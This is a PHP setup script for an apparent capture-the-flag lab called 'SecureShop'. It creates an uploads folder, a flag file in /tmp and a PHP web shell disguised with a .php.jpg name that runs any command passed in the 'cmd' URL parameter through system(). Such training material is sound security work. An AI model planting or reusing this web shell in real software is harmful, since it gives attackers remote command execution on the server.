
<?php
// ============================================================================
// FILE: create_test_files.php - Script to Create Test Files for RCE
// ============================================================================

// Run this script to create necessary directories and test files

// Create uploads directory
$uploadDir = 'uploads/';
if (!is_dir($uploadDir)) {
    mkdir($uploadDir, 0755, true);
    echo "Created uploads directory\n";
}

// Create a sample vulnerable file for testing
$testShell = '<?php
// Test shell for RCE demonstration
if (isset($_GET["cmd"])) {
    $cmd = $_GET["cmd"];
    echo "<pre>";
    system($cmd);
    echo "</pre>";
}

// Hidden flag for file upload RCE
echo "<!-- Flag: THM{file_upload_rce_achieved} -->";
?>

<!DOCTYPE html>
<html>
<head>
    <title>File Upload Test</title>
</head>
<body>
    <h2>File Upload RCE Test</h2>
    <p>If you can see this page, the file upload vulnerability is exploitable.</p>
    <p>Try adding ?cmd=whoami to the URL to test command execution.</p>
</body>
</html>';

file_put_contents($uploadDir . 'test_shell.php.jpg', $testShell);
echo "Created test shell file\n";

// Create images directory
$imagesDir = 'images/';
if (!is_dir($imagesDir)) {
    mkdir($imagesDir, 0755, true);
    echo "Created images directory\n";
}

// Create a simple placeholder image
$placeholderSVG = '<svg width="300" height="200" xmlns="http://www.w3.org/2000/svg">
    <rect width="100%" height="100%" fill="#f0f0f0"/>
    <text x="50%" y="50%" font-family="Arial" font-size="16" fill="#666" text-anchor="middle" dy=".3em">Product Image</text>
</svg>';

file_put_contents($imagesDir . 'placeholder.jpg', $placeholderSVG);
echo "Created placeholder image\n";

// Create flag file for RCE to find
$flagContent = "THM{secureshop_completely_pwned}\n";
$flagDir = '/tmp/';
if (is_writable($flagDir)) {
    file_put_contents($flagDir . 'root_flag.txt', $flagContent);
    echo "Created root flag file in /tmp/\n";
}

echo "Setup complete! SecureShop is ready for testing.\n";
?>